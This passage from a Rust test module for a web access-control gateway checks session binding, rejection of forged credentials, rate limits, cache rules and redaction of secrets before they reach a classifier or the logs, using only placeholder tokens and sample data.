        // The login request goes through judgement, as it does on the real path. Its verdict
        // hands back the digests of the values it sent, and the origin's echo is checked
        // against them.
        let request = RequestFacts {
            route: None,
            request_headers: &[],
            method_overrides: &[],
            body_over_limit: false,
            headers: &[],
            request_id: RID,
            method: "POST",
            path: "/login",
            query: None,
            content_type: Some("application/json"),
            body: body.as_bytes(),
            credential: None,
            client: "10.0.0.1",
            now_ms: 0,
        };
        let verdict = judge.judge(&site, &request).await;
        assert!(
            verdict.forward,
            "the login is forwarded, so its values are sent"
        );
        assert!(
            verdict
                .sent
                .contains(&judge.key.mac("value", token.as_bytes())),
            "the token the login sent is among the digests the verdict hands back"
        );
        let login = judge.observe(
            &site,
            &Observation {
                sent: verdict.sent.as_slice(),
                echo: verdict.echo.as_slice(),
                ..json_login(body.as_bytes(), "10.0.0.1", 0)
            },
        );
        assert_eq!(
            login.pending_values, None,
            "the echoed token is no candidate, so nothing is held"
        );
        let entry = judge
            .judge(&site, &get("/api/home", None, Some(token.as_str()), 1))
            .await;
        let traced = entry.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_unbound, Some(LoginUnbound::Unmatched));
        assert_eq!(traced.login_request_id, None);
    }

    #[tokio::test]
    async fn a_bearer_scheme_is_removed_before_a_long_token_is_matched() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = SiteSpec::from_json(
            r#"{"name":"emr","hosts":["emr.test"],"origin":"http://o:1","session":{"header":"Authorization"},
               "entries":["/login","/api/home"],"mode":"enforce"}"#,
        )
        .expect("the test site is valid");
        let token = long_login_token(1);
        judge.observe(
            &site,
            &json_login(login_body(&token, 6).as_bytes(), "10.0.0.1", 0),
        );
        let bearer = format!("Bearer {token}");
        let verdict = judge
            .judge(&site, &get("/api/home", None, Some(bearer.as_str()), 1))
            .await;
        let traced = verdict.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_request_id.as_deref(), Some(RID));
    }

    #[tokio::test]
    async fn two_held_logins_issuing_one_long_credential_take_nothing() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = basket_site();
        let token = long_login_token(1);
        let body = login_body(&token, 6);
        judge.observe(&site, &json_login(body.as_bytes(), "10.0.0.1", 0));
        judge.observe(&site, &json_login(body.as_bytes(), "10.0.0.2", 1));
        let verdict = judge
            .judge(&site, &get("/api/home", None, Some(token.as_str()), 2))
            .await;
        let traced = verdict.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_unbound, Some(LoginUnbound::Ambiguous));
        assert_eq!(traced.login_request_id, None);
    }

    #[tokio::test]
    async fn failed_origin_responses_teach_nothing() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        let mut failed = list_response("alice", 0);
        failed.status = 500;
        judge.observe(&site, &failed);
        let verdict = judge
            .judge(&site, &get("/api/patients/7", None, Some("alice"), 1))
            .await;
        assert!(!verdict.forward);
    }

    #[tokio::test]
    async fn unstructured_bodies_always_go_to_jev() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site("");
        confirm(&judge, &site, "alice");
        let upload = RequestFacts {
            route: None,
            request_headers: &[],
            method_overrides: &[],
            body_over_limit: false,
            headers: &[],
            method: "POST",
            content_type: Some("application/octet-stream"),
            body: b"\x00\x01data",
            ..get("/api/upload", None, Some("alice"), 0)
        };
        judge.judge(&site, &upload).await;
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_site_without_advanced_keeps_the_code_defaults() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        confirm(&judge, &site(""), "alice");
        judge
            .judge(
                &site(""),
                &get("/api/search", Some("q=default1x"), Some("alice"), 0),
            )
            .await;
        assert_eq!(fake.timeouts(), [crate::jev::TIMEOUT]);
    }

    #[tokio::test]
    async fn a_site_jev_timeout_replaces_the_default() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let plain = site(r#","mode":"enforce""#);
        let tuned = site(r#","mode":"enforce","advanced":{"jev_timeout_ms":3000}"#);
        confirm(&judge, &plain, "alice");
        confirm(&judge, &tuned, "bob");
        judge
            .judge(&plain, &get("/api/patients/D1", None, Some("alice"), 0))
            .await;
        judge
            .judge(&tuned, &get("/api/patients/D2", None, Some("bob"), 0))
            .await;
        assert_eq!(
            fake.timeouts(),
            [crate::jev::TIMEOUT, Duration::from_millis(3000)]
        );
    }

    #[tokio::test]
    async fn a_site_session_limit_replaces_the_default() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce","advanced":{"session_calls_per_minute":2}"#);
        confirm(&judge, &site, "alice");
        for index in 0..2 {
            let query = format!("q=v{index}x");
            let verdict = judge
                .judge(
                    &site,
                    &get("/api/search", Some(&query), Some("alice"), 1_000),
                )
                .await;
            assert!(verdict.forward);
        }
        let over = judge
            .judge(
                &site,
                &get("/api/search", Some("q=over1x"), Some("alice"), 2_000),
            )
            .await;
        assert!(!over.forward);
        assert_eq!(over.refuse_status, 429);
        assert_eq!(over.record.trace.refused.as_deref(), Some("rate_limited"));
        assert_eq!(
            over.record.jev.unwrap().failure.as_deref(),
            Some("JEV_CALL_LIMIT")
        );
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn a_credential_the_origin_has_not_answered_starts_no_session() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        assert_eq!(judge.site(site.name()).lock().store.len(), 1);
        // Made-up credentials: on a page without values, on an entry, and with a value for Jev.
        for index in 0..50 {
            let credential = format!("made-up-{index}");
            for (path, query) in [
                ("/api/home", None),
                ("/login", None),
                ("/api/search", Some("q=word1x")),
            ] {
                judge
                    .judge(&site, &get(path, query, Some(&credential), 1_000))
                    .await;
            }
        }
        assert_eq!(
            judge.session_count(),
            2,
            "only the answered session and the address's context are kept"
        );
        // The origin answers one of them: that one has a session from then on.
        confirm(&judge, &site, "made-up-7");
        assert_eq!(judge.session_count(), 3);
    }

    #[tokio::test]
    async fn a_forged_credential_the_origin_refuses_starts_no_session() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce","advanced":{"address_calls_per_minute":1}"#);
        // The request carries a made-up credential and a value the origin has not shown. Jev
        // allows it, it is forwarded, and the origin refuses it with 401.
        let forged = judge
            .judge(
                &site,
                &get(
                    "/api/patients",
                    Some("q=hello%20world"),
                    Some("forged-credential-1"),
                    1_000,
                ),
            )
            .await;
        assert!(forged.forward);
        // Judging the request created the address's context, and nothing for the credential.
        let before = judge.session_count();
        judge.observe(
            &site,
            &Observation {
                client: "10.0.0.9",
                path: "/api/patients",
                status: 401,
                content_type: None,
                body: b"",
                now_ms: 1_001,
                sent: &forged.sent,
                echo: &forged.echo,
                ..list_response("forged-credential-1", 0)
            },
        );
        assert_eq!(
            judge.session_count(),
            before,
            "a refused credential gets no session"
        );
        // The next request, with a value the address has not sent, still draws on its address's one call,
        // which is spent: an identical request would be answered from the allow cache instead.
        let again = judge
            .judge(
                &site,
                &get(
                    "/api/patients",
                    Some("q=other%20word"),
                    Some("forged-credential-1"),
                    2_000,
                ),
            )
            .await;
        assert!(!again.forward);
        assert_eq!(again.refuse_status, 429);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_forged_credential_whose_long_request_the_origin_refuses_starts_no_session() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        // More distinct tokens than a session may hold, so the request's values cannot all be
        // recorded and the session it would start stops learning.
        let body = (0..=TOKENS_MAX)
            .map(|index| format!("t{index}"))
            .collect::<Vec<_>>()
            .join(" ");
        let upload = RequestFacts {
            route: None,
            request_headers: &[],
            method: "POST",
            content_type: Some("text/plain"),
            body: body.as_bytes(),
            ..get("/api/patients", None, Some("forged-credential-2"), 1_000)
        };
        let forged = judge.judge(&site, &upload).await;
        assert!(forged.forward);
        assert!(forged.skip_learning);
        // Judging it starts no session for its credential: the address's context is the only one.
        assert_eq!(
            judge.session_count(),
            1,
            "judging a forwarded request starts no session for its credential"
        );
        judge.observe(
            &site,
            &Observation {
                method: "POST",
                client: "10.0.0.9",
                path: "/api/patients",
                status: 401,
                content_type: None,
                body: b"",
                now_ms: 1_001,
                sent: &forged.sent,
                typed: &forged.typed,
                echo: &forged.echo,
                skip_learning: forged.skip_learning,
                password: forged.password,
                delivery: Delivery::Answer,
                ..list_response("forged-credential-2", 0)
            },
        );
        assert_eq!(judge.session_count(), 1);
    }

    #[tokio::test]
    async fn a_credential_without_a_session_spends_the_budget_of_its_address() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce","advanced":{"address_calls_per_minute":2}"#);
        // Each request names a new credential and a new value: without a session they share the address's
        // calls, and an identical request would be answered from the address's allow cache instead.
        for index in 0..2 {
            let credential = format!("made-up-{index}");
            let query = format!("q=word{index}x");
            let verdict = judge
                .judge(
                    &site,
                    &get(
                        "/api/patients",
                        Some(query.as_str()),
                        Some(&credential),
                        1_000,
                    ),
                )
                .await;
            assert!(verdict.forward);
        }
        let over = judge
            .judge(
                &site,
                &get("/api/patients", Some("q=word2x"), Some("made-up-2"), 2_000),
            )
            .await;
        assert!(!over.forward);
        assert_eq!(over.refuse_status, 429);
        assert_eq!(over.record.trace.refused.as_deref(), Some("rate_limited"));
        assert_eq!(
            over.record.jev.unwrap().failure.as_deref(),
            Some("JEV_CALL_LIMIT")
        );
        assert_eq!(fake.calls(), 2);
        // A session the origin answered keeps its own budget.
        confirm(&judge, &site, "alice");
        let own = judge
            .judge(
                &site,
                &get("/api/search", Some("q=word1x"), Some("alice"), 3_000),
            )
            .await;
        assert!(own.forward);
    }

    #[tokio::test]
    async fn a_credential_without_a_session_hits_the_default_address_limit() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        // No credential here has a session, so all thirty calls draw on the address's default budget.
        for index in 0..30 {
            let credential = format!("made-up-{index}");
            let query = format!("q=word{index}x");
            let verdict = judge
                .judge(
                    &site,
                    &get(
                        "/api/patients",
                        Some(query.as_str()),
                        Some(&credential),
                        1_000 + index,
                    ),
                )
                .await;
            assert!(
                verdict.forward,
                "request {index} should be judged and allowed"
            );
        }
        assert_eq!(fake.calls(), 30);
        let over = judge
            .judge(
                &site,
                &get(
                    "/api/patients",
                    Some("q=word30x"),
                    Some("made-up-30"),
                    2_000,
                ),
            )
            .await;
        assert!(!over.forward);
        assert_eq!(over.refuse_status, 429);
        assert_eq!(over.record.outcome, Outcome::Blocked);
        assert_eq!(over.record.decision_path, DecisionPath::JevUnavailable);
        assert_eq!(over.record.trace.refused.as_deref(), Some("rate_limited"));
        assert_eq!(
            over.record.jev.unwrap().failure.as_deref(),
            Some("JEV_CALL_LIMIT")
        );
        assert_eq!(fake.calls(), 30);
    }

    #[tokio::test]
    async fn a_site_address_limit_replaces_the_default() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce","advanced":{"address_calls_per_minute":1}"#);
        // Sessionless entry requests are limited by client address.
        let first = judge
            .judge(&site, &get("/login", Some("name=first1"), None, 0))
            .await;
        assert!(first.forward);
        let second = judge
            .judge(&site, &get("/login", Some("name=second1"), None, 1_000))
            .await;
        assert!(!second.forward);
        assert_eq!(second.refuse_status, 429);
        assert_eq!(second.record.trace.refused.as_deref(), Some("rate_limited"));
        assert_eq!(
            second.record.jev.unwrap().failure.as_deref(),
            Some("JEV_CALL_LIMIT")
        );
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_zero_cache_minutes_judges_every_repeat() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","advanced":{"allow_cache_minutes":0}"#);
        confirm(&judge, &site, "alice");
        for now in [0, 60_000] {
            let verdict = judge
                .judge(
                    &site,
                    &get("/api/search", Some("q=same1x"), Some("alice"), now),
                )
                .await;
            assert_eq!(verdict.record.decision_path, DecisionPath::JevAllow);
        }
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn site_secret_fields_are_redacted_before_jev_sees_them() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let plain = site("");
        let guarded = site(r#","advanced":{"secret_fields":["ssn"]}"#);
        let login = |body: &'static [u8]| RequestFacts {
            route: None,
            request_headers: &[],
            method_overrides: &[],
            body_over_limit: false,
            headers: &[],
            method: "POST",
            path: "/login",
            content_type: Some("application/json"),
            body,
            ..get("/login", None, None, 0)
        };
        judge.judge(&plain, &login(br#"{"ssn":"123456789"}"#)).await;
        judge
            .judge(&guarded, &login(br#"{"ssn":"987654321"}"#))
            .await;
        let sent = fake.sent.lock().unwrap();
        assert!(
            sent[0].contains("123456789"),
            "the built-in words do not cover ssn"
        );
        assert!(!sent[1].contains("987654321"));
        assert!(sent[1].contains("<redacted>"));
    }

    #[tokio::test]
    async fn a_site_synonym_lets_a_short_value_count_as_shown() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let plain = site(r#","mode":"enforce""#);
        let synonym = site(r#","mode":"enforce","advanced":{"synonyms":[["wallet","account"]]}"#);
        confirm(&judge, &plain, "alice");
        // The account list showed id 7 to this session.
        judge.observe(
            &plain,
            &Observation {
                route: None,
                request_id: RID,
                unread: None,
                would_block: false,
                credential: Some("alice"),
                client: "10.0.0.1",
                location: None,
                issued_credential: None,
                method: "GET",
                path: "/api/Accounts",
                status: 200,
                content_type: Some("application/json"),
                body: br#"{"id":7,"name":"Acme"}"#,
                now_ms: 0,
                sent: &[],
                typed: &[],
                echo: &[],
                skip_learning: false,
                password: false,
                delivery: Delivery::Answer,
            },
        );
        let request = get(
            "/api/accounts/7/transfers",
            Some("walletId=7"),
            Some("alice"),
            1_000,
        );
        let without = judge.judge(&plain, &request).await;
        assert!(!without.forward, "walletId does not name an account");
        assert_eq!(fake.calls(), 1);
        let with = judge
            .judge(
                &synonym,
                &RequestFacts {
                    route: None,
                    request_headers: &[],
                    method_overrides: &[],
                    body_over_limit: false,
                    headers: &[],
                    now_ms: 2_000,
                    ..request.clone()
                },
            )
            .await;
        assert!(with.forward);
        assert_eq!(with.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1);
    }

    #[test]
    fn a_list_response_is_summarized_without_its_values() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        let summary = judge.observe(&site, &list_response("alice", 0));
        assert_eq!(summary.observed, Observed::Json);
        assert_eq!(summary.skip, None);
        assert_eq!(summary.values, 5);
        assert_eq!(summary.new_values, 5);
        assert!(summary.entry_passed);
        let fields: Vec<(&str, usize)> = summary
            .fields
            .iter()
            .map(|field| (field.field.as_str(), field.count))
            .collect();
        assert_eq!(fields, [("id", 2), ("name", 2), ("age", 1)]);
    }

    /// The same site under another name: its values fingerprint differently.
    fn other_site() -> SiteSpec {
        SiteSpec::from_json(
            r#"{"name":"clinic","hosts":["clinic.test"],"origin":"http://o:1","session":{"cookie":"SID"},
               "entries":["/login","/api/home","/api/patients","/share/*"],"bypass":["/static/*"],"mode":"enforce"}"#,
        )
        .unwrap()
    }

    const ITEM_ID_SLOT: &str = "GET /api/patients items[].id";

    #[test]
    fn a_value_fingerprints_alike_in_every_session_of_a_site_and_apart_across_sites() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        let alice = judge.observe(&site, &list_response("alice", 0));
        let bob = judge.observe(&site, &list_response("bob", 1));
        assert_eq!(alice.fingerprints.get(ITEM_ID_SLOT).map(Vec::len), Some(2));
        assert_eq!(alice.fingerprints, bob.fingerprints);
        let clinic = judge.observe(&other_site(), &list_response("alice", 2));
        assert!(clinic.fingerprints.keys().eq(alice.fingerprints.keys()));
        assert_ne!(clinic.fingerprints, alice.fingerprints);
    }

    #[test]
    fn a_position_keeps_its_smallest_fingerprints_whatever_order_they_come_in() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        let items: Vec<String> = (0..20).map(|i| format!(r#"{{"id":"id-{i}"}}"#)).collect();
        let listed = format!(r#"{{"items":[{}]}}"#, items.join(","));
        let together = Observation {
            body: listed.as_bytes(),
            ..list_response("alice", 0)
        };
        let summary = judge.observe(&site, &together);
        // Each id observed alone, in a session of its own, gives every
        // fingerprint the position has; the smallest eight of them are expected.
        let mut alone = Vec::new();
        for i in 0..20 {
            let single_body = format!(r#"{{"items":[{{"id":"id-{i}"}}]}}"#);
            let credential = format!("solo-{i}");
            let single = Observation {
                body: single_body.as_bytes(),
                ..list_response(&credential, 1)
            };
            alone.extend(judge.observe(&site, &single).fingerprints[ITEM_ID_SLOT].clone());
        }
        alone.sort();
        alone.truncate(FINGERPRINTS_PER_SLOT_MAX);
        assert_eq!(summary.fingerprints[ITEM_ID_SLOT], alone);
    }

    #[test]
    fn a_response_records_at_most_sixteen_positions_and_never_the_values() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        let fields: Vec<String> = (0..20)
            .map(|i| format!(r#""field{i:02}":"Ada Lovelace {i}""#))
            .collect();
        let body = format!("{{{}}}", fields.join(","));
        let observed = Observation {
            body: body.as_bytes(),
            ..list_response("alice", 0)
        };
        let summary = judge.observe(&site, &observed);
        assert_eq!(summary.values, 20);
        assert_eq!(summary.fingerprints.len(), FINGERPRINT_SLOTS_MAX);
        assert!(summary.fingerprints.values().all(|digests| {
            digests.len() == 1
                && digests[0].len() == 16
                && digests[0].bytes().all(|byte| byte.is_ascii_hexdigit())
        }));
        let json = serde_json::to_string(&summary).unwrap();
        assert!(!json.contains("Ada Lovelace"));
    }

    #[test]
    fn a_response_that_is_not_read_says_why() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        let mut failed = list_response("alice", 0);
        failed.status = 500;
        let summary = judge.observe(&site, &failed);
        assert_eq!(summary.skip, Some(Skip::Status));
        assert_eq!(summary.values, 0);
        assert_eq!(judge.session_count(), 0);

        let mut large = list_response("alice", 0);
        large.unread = Some(Skip::TooLarge);
        large.body = &[];
        let summary = judge.observe(&site, &large);
        assert_eq!(summary.skip, Some(Skip::TooLarge));
        assert_eq!(summary.values, 0);
    }

    #[tokio::test]
    async fn a_jev_record_says_what_was_asked_and_answered() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(&site, &list_response("alice", 0));
        let verdict = judge
            .judge(
                &site,
                &get("/api/patients/D4411", None, Some("alice"), 1_000),
            )
            .await;
        let jev = verdict.record.jev.expect("Jev was asked");
        assert!(jev.prompt.starts_with("jq_") && jev.prompt.len() == 19);
        assert_eq!((jev.route.as_str(), jev.model.as_str()), ("fake", "fake"));
        assert_eq!(jev.timeout_ms, 2_000);
        assert_eq!(jev.trim, Some(0));
        assert_eq!(jev.conclusion, Some(Conclusion::Deny));
        assert_eq!(jev.http_status, Some(200));
        assert!(jev.access["DENY"] > 0.5);
        assert!(jev.request_bytes.is_some_and(|bytes| bytes > 0));
        assert!(
            jev.state
                .as_deref()
                .is_some_and(|state| state.contains("D4411"))
        );
        assert!(jev.failure.is_none());
    }

    #[tokio::test]
    async fn a_refused_jev_call_keeps_its_status_and_reply() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(&site, &list_response("alice", 0));
        let cases = [
            (
                JevFailure::Http {
                    status: 503,
                    body: b"busy, try later".to_vec(),
                },
                503,
                "busy, try later",
                "JEV_HTTP_ERROR",
            ),
            (
                JevFailure::RateLimited {
                    body: b"slow down".to_vec(),
                },
                429,
                "slow down",
                "JEV_RATE_LIMITED",
            ),
        ];
        for (failure, status, reply, code) in cases {
            fake.fail(failure);
            let verdict = judge
                .judge(
                    &site,
                    &get("/api/patients/D4411", None, Some("alice"), 1_000),
                )
                .await;
            let record = verdict.record;
            let jev = record.jev.expect("Jev was asked");
            assert_eq!(jev.http_status, Some(status));
            assert_eq!(jev.response.as_deref(), Some(reply));
            assert_eq!(jev.failure.as_deref(), Some(code));
            assert_eq!(record.decision_path, DecisionPath::JevUnavailable);
            assert_eq!(record.outcome, Outcome::Blocked);
        }
    }

    #[tokio::test]
    async fn a_cached_allow_names_the_request_that_was_allowed() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        let first = judge
            .judge(
                &site,
                &get("/api/patients/D4411", None, Some("alice"), 1_000),
            )
            .await;
        assert_eq!(first.record.decision_path, DecisionPath::JevAllow);
        let second = judge
            .judge(
                &site,
                &get("/api/patients/D4411", None, Some("alice"), 2_000),
            )
            .await;
        assert_eq!(second.record.decision_path, DecisionPath::CachedAllow);
        assert_eq!(
            second.record.trace.cache_source.as_deref(),
            Some("req_00000000000000000000000000000002")
        );
    }

    #[tokio::test]
    async fn a_truncated_request_is_never_allowed_from_the_cache() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        // The gateway cannot read this body, so the same visible values can hide any
        // remainder: the allow of one such request says nothing about the next.
        for now_ms in [1_000, 2_000] {
            let request = RequestFacts {
                method: "POST",
                content_type: Some("application/json"),
                body: b"{broken",
                ..get("/api/patients/D4411", None, Some("alice"), now_ms)
            };
            let verdict = judge.judge(&site, &request).await;
            assert!(verdict.record.trace.values_truncated);
            assert_eq!(verdict.record.decision_path, DecisionPath::JevAllow);
        }
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn an_over_limit_prefix_is_judged_as_truncated_and_never_allowed_from_the_cache() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        // A well-formed form prefix: only the flag from the gateway says that more follows. Each
        // request is judged again, whatever the first answer was (docs/01 section 1.4).
        for now_ms in [1_000, 2_000] {
            let request = RequestFacts {
                method: "POST",
                content_type: Some("application/x-www-form-urlencoded"),
                body: b"note=hello&q=1",
                body_over_limit: true,
                ..get("/api/patients/D4411", None, Some("alice"), now_ms)
            };
            let verdict = judge.judge(&site, &request).await;
            assert!(verdict.record.trace.values_truncated);
            assert!(verdict.record.trace.body_over_limit);
            assert_eq!(verdict.record.trace.body_bytes, 14);
            assert_eq!(verdict.record.decision_path, DecisionPath::JevAllow);
        }
        assert_eq!(fake.calls(), 2);
        // The same bytes read whole are not truncated and carry no over-limit flag.
        let request = RequestFacts {
            method: "POST",
            content_type: Some("application/x-www-form-urlencoded"),
            body: b"note=hello&q=1",
            ..get("/api/patients/D4411", None, Some("alice"), 3_000)
        };
        let verdict = judge.judge(&site, &request).await;
        assert!(!verdict.record.trace.values_truncated);
        assert!(!verdict.record.trace.body_over_limit);
    }

    #[tokio::test]
    async fn the_state_and_the_trace_line_up_value_by_value() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(&site, &list_response("alice", 5_000));
        let query = format!("token=Sekr3t&note={}", "x".repeat(300));
        let request = RequestFacts {
            route: None,
            request_headers: &[],
            method_overrides: &[],
            body_over_limit: false,
            headers: &[],
            request_id: "req_00000000000000000000000000000003",
            method: "POST",
            path: "/api/patients/7/notes",
            query: Some(&query),
            content_type: Some("application/json"),
            body: br#"{"ids":[7,9,42],"text":"hello"}"#,
            credential: Some("alice"),
            client: "10.0.0.9",
            now_ms: 1_000,
        };
        let verdict = judge.judge(&site, &request).await;
        let record = verdict.record;
        let jev = record.jev.expect("Jev was asked");
        let state_text = jev.state.expect("the state was sent");
        assert!(!state_text.contains("Sekr3t"));
        let state: serde_json::Value = serde_json::from_str(&state_text).unwrap();
        let shown = state["request"]["values"].as_array().unwrap();
        let traced: Vec<&xshield_core::context::TraceValue> = record
            .trace
            .values
            .iter()
            .filter(|value| !value.inert)
            .collect();
        assert_eq!(shown.len(), traced.len());
        for (state_value, trace_value) in shown.iter().zip(&traced) {
            assert_eq!(state_value["at"].as_str(), Some(trace_value.at.as_str()));
            for (index, text) in state_value["seen_as"]
                .as_array()
                .unwrap()
                .iter()
                .enumerate()
            {
                let source = trace_value
                    .sources
                    .get(index)
                    .expect("a source per seen_as");
                let expected = format!("{} @ {}", source.field, source.request);
                assert_eq!(text.as_str(), Some(expected.as_str()));
            }
        }
        assert_eq!(shown.iter().filter(|v| v["at"] == "body.ids[]").count(), 3);
        assert_eq!(traced.iter().filter(|v| v.at == "body.ids[]").count(), 3);

        // Inert values stay out of the state but still appear in the trace; the
        // secret is redacted in both.
        let token = record
            .trace
            .values
            .iter()
            .find(|v| v.at == "query.token")
            .expect("token");
        assert_eq!((token.value.as_str(), token.len), ("<redacted>", Some(6)));
        let state_token = shown
            .iter()
            .find(|v| v["at"] == "query.token")
            .expect("token");
        assert_eq!(state_token["value"], "<redacted>");

        let note = traced.iter().find(|v| v.at == "query.note").expect("note");
        assert!(note.clipped);
        assert_eq!((note.value.chars().count(), note.len), (256, Some(300)));
        let state_note = shown
            .iter()
            .find(|v| v["at"] == "query.note")
            .expect("note");
        assert_eq!(state_note["value"].as_str().map(str::len), Some(300));

        let seven = traced.iter().find(|v| v.at == "path[2]").expect("path[2]");
        assert_eq!(seven.sources[0].request_id.as_deref(), Some(RID));
        assert_eq!(seven.sources[0].at_millis, Some(5_000));

        let state_recent = state["recent"].as_array().map_or(0, Vec::len);
        let traced_recent = record
            .trace
            .session
            .as_ref()
            .and_then(|session| session.recent.as_ref())
            .map_or(0, Vec::len);
        assert!(state_recent <= traced_recent);
        assert!(!record.query.unwrap_or_default().contains("Sekr3t"));
    }

    #[test]
    fn credentials_are_read_from_the_configured_place() {
        let cookie = site("");
        assert_eq!(
            Judge::<FakeJev>::credential_from(&cookie, Some("a=1; SID=abc; b=2"), Some("ignored")),
            Some("abc")
        );
        assert_eq!(
            Judge::<FakeJev>::credential_from(&cookie, Some("SIDX=abc"), None),
            None
        );
        assert_eq!(Judge::<FakeJev>::credential_from(&cookie, None, None), None);
        let header = SiteSpec::from_json(
            r#"{"name":"h","hosts":["h.test"],"origin":"http://o:1","session":{"header":"Authorization"},"entries":["/login"]}"#,
        )
        .unwrap();
        assert_eq!(
            Judge::<FakeJev>::credential_from(&header, Some("SID=x"), Some("Bearer t")),
            Some("Bearer t")
        );
    }

    #[tokio::test]
    async fn a_bearer_token_repeated_without_its_scheme_reaches_neither_jev_nor_the_log() {
        use crate::state::REDACTED;
        const TOKEN: &str = "tok-5ecret-0123456789";
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = SiteSpec::from_json(
            r#"{"name":"h","hosts":["h.test"],"origin":"http://o:1","session":{"header":"Authorization"},"entries":["/login"],"mode":"enforce"}"#,
        )
        .unwrap();
        let credential = format!("Bearer {TOKEN}");
        confirm(&judge, &site, &credential);
        let path = format!("/api/echo/{TOKEN}/detail");
        let query = format!("t={TOKEN}&page=2");
        let body = format!(r#"{{"jwt":"{TOKEN}","note":"x"}}"#);
        let request = RequestFacts {
            method: "POST",
            content_type: Some("application/json"),
            body: body.as_bytes(),
            ..get(&path, Some(&query), Some(&credential), 1_000)
        };
        let first = judge.judge(&site, &request).await;
        assert_eq!(first.record.decision_path, DecisionPath::JevAllow);
        // The origin answers, so the request joins the session's recent requests and origins.
        judge.observe(
            &site,
            &Observation {
                path: &path,
                method: "POST",
                body: br#"{"id":"41"}"#,
                ..list_response(&credential, 1_500)
            },
        );
        let second = judge
            .judge(&site, &get("/api/items/41", None, Some(&credential), 2_000))
            .await;
        let third = judge
            .judge(&site, &get("/api/items/77", None, Some(&credential), 3_000))
            .await;
        assert!(fake.calls() >= 2, "later requests are asked about too");
        assert!(
            fake.sent
                .lock()
                .unwrap()
                .iter()
                .skip(1)
                .any(|sent| sent.contains("/api/echo/<redacted>/detail")),
            "a later state quotes the earlier request, without the token"
        );

        for sent in fake.sent.lock().unwrap().iter() {
            assert!(!sent.contains(TOKEN), "Jev was sent the token: {sent}");
        }
        for judgement in [&first, &second, &third] {
            let row = serde_json::to_string(&judgement.record).unwrap();
            assert!(!row.contains(TOKEN), "the log row carries the token: {row}");
        }
        assert_eq!(first.record.path, format!("/api/echo/{REDACTED}/detail"));
        assert_eq!(
            first.record.query.as_deref(),
            Some(format!("{REDACTED}&page=2").as_str())
        );
        // A row refused before judging redacts the same way.
        let refused = refused_row(Some(&site), &request, DecisionPath::BodyNotInspectable, 413);
        assert!(!serde_json::to_string(&refused).unwrap().contains(TOKEN));
    }

    #[test]
    fn a_response_structure_is_reported_when_it_is_new_or_changes() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        let first = judge.observe(&site, &list_response("alice", 0));
        let shape = first
            .shape
            .expect("the first structure of a route is reported");
        assert!(
            shape
                .iter()
                .any(|field| field.path == "items[].id" && field.kind == "string")
        );
        assert!(
            judge
                .observe(&site, &list_response("alice", 1))
                .shape
                .is_none()
        );
        // Values change, the structure does not: nothing new to report.
        let other_values = Observation {
            body: br#"{"items":[{"id":"8","name":"C","age":3}]}"#,
            ..list_response("alice", 2)
        };
        assert!(judge.observe(&site, &other_values).shape.is_none());
        // A new field is a new structure, reported again.
        let changed = Observation {
            body: br#"{"items":[{"id":"7","name":"A","age":8,"ward":3}]}"#,
            ..list_response("alice", 3)
        };
        assert!(judge.observe(&site, &changed).shape.is_some());
    }

    #[test]
    fn each_site_reports_a_route_structure_once() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let emr = site(r#","mode":"enforce""#);
        let billing = SiteSpec::from_json(
